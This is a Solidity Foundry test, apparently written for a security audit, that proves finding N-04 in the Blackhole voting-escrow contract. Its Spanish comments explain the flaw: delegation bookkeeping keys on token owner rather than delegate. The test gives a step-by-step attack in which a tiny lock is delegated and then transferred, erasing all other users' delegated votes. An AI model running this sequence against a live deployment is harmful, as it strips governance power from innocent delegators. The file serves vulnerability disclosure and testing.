// SPDX-License-Identifier: MIT
pragma solidity 0.8.13;

import "./BlackholeBase.sol";

/// N-04: VotingDelegationLib.moveTokenDelegates reconstruye la lista del representante de origen guardando solo
/// los tokens cuyo ownerOf == srcRep. Como srcRep es el DELEGADO (no el duenio), cualquier transferencia/burn de un
/// token delegado borra TODOS los tokens que otros delegaron a ese representante.
contract DelegationWipeTest is BlackholeBase {
    address alice = address(0xA11CE);
    address bob = address(0xB0B);
    address dave = address(0xDA7E);   // delegado
    address eve = address(0xE7E);     // atacante
    address eve2 = address(0xE7E2);

    function setUp() public {
        _deploy();
    }

    function test_transferencia_de_un_delegador_borra_votos_delegados_de_otros() public {
        uint256 a = _lock(alice, 1_000e18, MAXTIME, true); // smNFT (cuenta para BlackGovernor)
        uint256 b = _lock(bob, 2_000e18, MAXTIME, true);
        vm.prank(alice);
        ve.delegate(dave);
        vm.prank(bob);
        ve.delegate(dave);

        vm.warp(block.timestamp + 10);
        vm.roll(block.number + 5);
        uint256 antes = ve.getVotes(dave);
        assertEq(antes, ve.balanceOfNFT(a) + ve.balanceOfNFT(b), "dave tiene los votos de alice y bob");
        uint256 snap = block.timestamp;

        // El atacante crea un lock minimo, lo delega a dave y lo transfiere a otra cuenta suya
        vm.warp(block.timestamp + 10);
        vm.roll(block.number + 5);
        uint256 e = _lock(eve, 1e18, MAXTIME, false);
        vm.prank(eve);
        ve.delegate(dave);
        vm.warp(block.timestamp + 10);
        vm.roll(block.number + 5);
        vm.prank(eve);
        ve.transferFrom(eve, eve2, e);

        // dave pierde TODOS los votos delegados (alice y bob siguen delegando y siguen siendo duenios)
        assertEq(ve.delegates(alice), dave);
        assertEq(ve.delegates(bob), dave);
        assertEq(ve.getVotes(dave), 0, "votos delegados borrados");
        assertEq(ve.getsmNFTPastVotes(dave, block.timestamp), 0, "poder en BlackGovernor borrado");
        assertGt(ve.getPastVotes(dave, snap), 0, "antes del ataque si los tenia");
        // y no reaparecen en ninguna otra cuenta
        assertEq(ve.getVotes(alice), 0);
        assertEq(ve.getVotes(bob), 0);
        assertGt(antes, 0);
    }
}
